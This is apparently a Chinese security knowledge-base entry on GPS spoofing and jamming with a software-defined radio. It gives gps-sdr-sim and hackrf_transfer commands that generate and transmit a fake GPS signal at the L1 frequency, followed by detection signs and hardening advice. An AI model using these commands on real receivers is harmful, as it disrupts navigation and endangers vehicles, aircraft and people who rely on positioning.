---
title: [近源] GPS 欺骗与干扰
cve: -
severity: medium
cvss: 6.4
product: GPS / GNSS 接收机
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
GPS 信号极弱（-130 dBm），一台 SDR 就能压制或伪造，让接收机定位到任意位置。

## 工具
```
HackRF / USRP + gps-sdr-sim
生成任意轨迹的基带信号，从 SDR 发出
```

## 流程
```bash
# 1 生成轨迹
./gps-sdr-sim -e brdc3540.14n -l 40.7128,-74.0060,100 -b 8 -d 300

# 2 发出去
hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 0
```

## 检测（判断是否被欺骗）
```
信号强度异常高（正常 GPS 是 -130 dBm，欺骗信号常 > -100）
同时看到 >4 颗卫星但位置跳变
AGC 值异常
```

## 加固
```
用多星座（GPS + 北斗 + GLONASS）交叉验证
加 IMU 融合
关键场景用加密 GNSS（Galileo OSNMA）
```
